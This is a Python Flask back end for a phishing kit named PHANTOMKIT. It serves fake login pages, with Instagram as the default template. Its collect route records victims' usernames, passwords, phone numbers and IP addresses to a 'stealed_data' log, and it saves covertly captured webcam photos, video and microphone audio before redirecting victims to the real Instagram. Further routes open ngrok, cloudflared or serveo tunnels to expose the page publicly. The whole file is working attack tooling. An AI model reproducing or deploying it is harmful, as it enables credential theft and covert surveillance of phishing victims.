from flask import Flask, request, jsonify, send_file, send_from_directory
import json
import os
import base64
import subprocess
from datetime import datetime

app = Flask(__name__)
app.config['MAX_CONTENT_LENGTH'] = 200 * 1024 * 1024

# ---- PATHS ----
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
TEMPLATES_DIR = os.path.join(BASE_DIR, 'templates')
DATA_DIR = os.path.join(BASE_DIR, 'data')
STATIC_DIR = os.path.join(BASE_DIR, 'static')

# Create directories
os.makedirs(TEMPLATES_DIR, exist_ok=True)
os.makedirs(os.path.join(DATA_DIR, 'victim_pics'), exist_ok=True)
os.makedirs(os.path.join(DATA_DIR, 'victim_sounds'), exist_ok=True)
os.makedirs(os.path.join(DATA_DIR, 'victim_videos'), exist_ok=True)
os.makedirs(STATIC_DIR, exist_ok=True)

LOG_FILE = os.path.join(DATA_DIR, 'stealed_data.txt')

# ---- GLOBAL STATE ----
CURRENT_TEMPLATE = "instagram"  # Default

def get_client_ip():
    if request.headers.get('X-Forwarded-For'):
        return request.headers.get('X-Forwarded-For').split(',')[0].strip()
    if request.headers.get('X-Real-IP'):
        return request.headers.get('X-Real-IP')
    return request.remote_addr

# ---- ROUTES ----
@app.route('/')
def index():
    global CURRENT_TEMPLATE
    template_path = os.path.join(TEMPLATES_DIR, f'{CURRENT_TEMPLATE}.html')
    if os.path.exists(template_path):
        return send_file(template_path)
    return f"Template '{CURRENT_TEMPLATE}' not found. Create it in templates/", 404

@app.route('/admin')
def admin():
    return send_file(os.path.join(STATIC_DIR, 'dashboard.html'))

@app.route('/static/<path:path>')
def serve_static(path):
    return send_from_directory(STATIC_DIR, path)

@app.route('/data/<path:path>')
def serve_data(path):
    return send_from_directory(DATA_DIR, path)

@app.route('/set_template/<name>')
def set_template(name):
    global CURRENT_TEMPLATE
    template_path = os.path.join(TEMPLATES_DIR, f'{name}.html')
    if os.path.exists(template_path):
        CURRENT_TEMPLATE = name
        # Also write to a state file so CLI can read it
        with open(os.path.join(BASE_DIR, '.current_template'), 'w') as f:
            f.write(name)
        return jsonify({"status": "success", "template": name})
    return jsonify({"status": "error", "message": "Template not found"}), 404

@app.route('/collect', methods=['POST'])
def collect():
    global CURRENT_TEMPLATE
    data = request.get_json()
    if not data:
        return jsonify({"status": "error"}), 400

    timestamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
    client_ip = get_client_ip()
    saved_files = []
    
    # ---- SAVE IMAGE ----
    if data.get('front_image'):
        try:
            img_str = data['front_image']
            if ',' in img_str:
                img_str = img_str.split(',')[1]
            img_data = base64.b64decode(img_str)
            path = os.path.join(DATA_DIR, 'victim_pics', f'front_{timestamp}.jpg')
            with open(path, 'wb') as f:
                f.write(img_data)
            saved_files.append("Image")
        except Exception as e:
            print(f"[ERROR] Image: {e}")

    # ---- SAVE VIDEO ----
    if data.get('front_video'):
        try:
            vid_str = data['front_video']
            if ',' in vid_str:
                vid_str = vid_str.split(',')[1]
            vid_data = base64.b64decode(vid_str)
            path = os.path.join(DATA_DIR, 'victim_videos', f'front_{timestamp}.webm')
            with open(path, 'wb') as f:
                f.write(vid_data)
            saved_files.append("Video")
        except Exception as e:
            print(f"[ERROR] Video: {e}")

    # ---- SAVE AUDIO ----
    if data.get('audio'):
        try:
            aud_str = data['audio']
            if ',' in aud_str:
                aud_str = aud_str.split(',')[1]
            aud_data = base64.b64decode(aud_str)
            path = os.path.join(DATA_DIR, 'victim_sounds', f'mic_{timestamp}.wav')
            with open(path, 'wb') as f:
                f.write(aud_data)
            saved_files.append("Audio")
        except Exception as e:
            print(f"[ERROR] Audio: {e}")

    # ---- LOG ----
    if saved_files:
        log_entry = {
            "timestamp": timestamp,
            "ip": client_ip,
            "username": data.get('username', ''),
            "password": data.get('password', ''),
            "phone": data.get('phone', ''),
            "template": CURRENT_TEMPLATE,
            "capture_number": data.get('capture_number', 0),
            "saved": saved_files
        }
        with open(LOG_FILE, 'a') as f:
            f.write(json.dumps(log_entry, indent=2) + "\n" + "-"*40 + "\n")
        print(f"[LOG] #{data.get('capture_number',0)} | {CURRENT_TEMPLATE} | {', '.join(saved_files)} | IP: {client_ip}")

    return jsonify({"status": "redirect", "url": "https://www.instagram.com"}), 200

@app.route('/api/status')
def status():
    log_count = 0
    if os.path.exists(LOG_FILE):
        with open(LOG_FILE, 'r') as f:
            content = f.read()
            log_count = content.count('"capture_number"')
    return jsonify({
        "template": CURRENT_TEMPLATE,
        "logs": log_count,
        "data_dir": DATA_DIR
    })

@app.route('/tunnel/<type>')
def start_tunnel(type):
    try:
        if type == 'cloudflare':
            subprocess.Popen(["cloudflared", "tunnel", "--url", "http://localhost:8080"], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            return jsonify({"status": "started", "url": "https://xxxx.trycloudflare.com (check terminal)"})
        elif type == 'ngrok':
            subprocess.Popen(["ngrok", "http", "8080"], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            return jsonify({"status": "started", "url": "http://localhost:4040"})
        elif type == 'serveo':
            subprocess.Popen(["ssh", "-R", "80:localhost:8080", "serveo.net"], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            return jsonify({"status": "started", "url": "https://xxxx.serveo.net"})
        elif type == 'local':
            return jsonify({"status": "started", "url": "http://localhost:8080"})
        else:
            return jsonify({"status": "error"}), 400
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

if __name__ == '__main__':
    # Load saved template from state file
    state_file = os.path.join(BASE_DIR, '.current_template')
    if os.path.exists(state_file):
        with open(state_file, 'r') as f:
            saved = f.read().strip()
            if saved and os.path.exists(os.path.join(TEMPLATES_DIR, f'{saved}.html')):
                CURRENT_TEMPLATE = saved
    
    print("[PHANTOMKIT] Server starting...")
    print(f"[PHANTOMKIT] Base Dir: {BASE_DIR}")
    print(f"[PHANTOMKIT] Templates: {TEMPLATES_DIR}")
    print(f"[PHANTOMKIT] Data: {DATA_DIR}")
    print(f"[PHANTOMKIT] Current Template: {CURRENT_TEMPLATE}")
    print(f"[PHANTOMKIT] Admin Dashboard: http://localhost:8080/admin")
    app.run(host='0.0.0.0', port=8080, debug=False)